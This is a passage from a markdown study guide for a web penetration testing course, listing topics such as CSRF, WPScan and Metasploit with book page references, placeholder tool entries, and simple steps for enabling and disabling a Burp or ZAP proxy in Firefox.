        - :wrench: **Tool**
            - **Tool** > action.
            - Run: `$ code ...`

[:point_up:][↑]

### AJAX XSS
- Book *4*, Pages *155-173*
    - **Section**
        - :wrench: **Tool**
            - **Tool** > action.
            - Run: `$ code ...`

[:point_up:][↑]

542.5 CSRF, Logic Flaws and Advanced Tools
---

### CSRF
- Book *2*, Pages *14-25*

[:point_up:][↑]

### Mobile MITM
- Book *2*, Pages *30-45*

[:point_up:][↑]

### Python
- Book *2*, Pages *58-64*

[:point_up:][↑]

### WPScan
- Book *2*, Pages *68-78*

[:point_up:][↑]

### w3af
- Book *2*, Pages *93-100*

[:point_up:][↑]

### Metasploit
- Book *2*, Pages *117-125*

[:point_up:][↑]

### When Tools Fail
- Book *2*, Pages *133-144*

[:point_up:][↑]

Common Tasks
---

### Enabling a Proxy
- Enable Burp/ZAP
    - Launch the proxy
        - :hourglass: ZAP can take ≈ 10 secs to load. Be patient!
        - :question: If a warning pops up, then there are multiple instances of Burp/ZAP running.
          Close the second instance and use the original one.
    - Use **Firefox**:
        - *Proxy Selector* > select *[proxy name]*
        - Visit the target site to prime the proxy with some traffic.

[:point_up:][↑]

### Disabling a Proxy
- Use **Firefox** > *Proxy Selector* > select *No Proxy*

[:point_up:][↑]

---

Study Guide: [Home](home), [Outline](outline), [Index](index), <!--[Labs](labs), -->[Glossary](glossary), [Appendix](appendix) or [Cheatsheets](cheatsheets).

<!-- Referenced Internal Links -->

[↑]: #table-of-contents (Table of Contents ↑)
[§a]: #enabling-a-proxy (Enable your Interception Proxy)
[§b]: #disabling-a-proxy (Disable your Interception Proxy)

<!-- Referenced External Links -->

[01]: https://httpd.apache.org/docs/trunk/mod/mod_userdir.html (Apache2 Manual: Module mod_userdir)
[02]: https://httpd.apache.org/docs/trunk/mod/mod_userdir.html#UserDir (Apache2 Manual: UserDir Directive)
[03]: https://httpd.apache.org/docs/trunk/howto/public_html.html (Apache2 Manual: Per-user web directories)
[04]: https://www.gnu.org/software/bash/manual/html_node/Tilde-Expansion.html (Bash Manual: Tilde Expansion)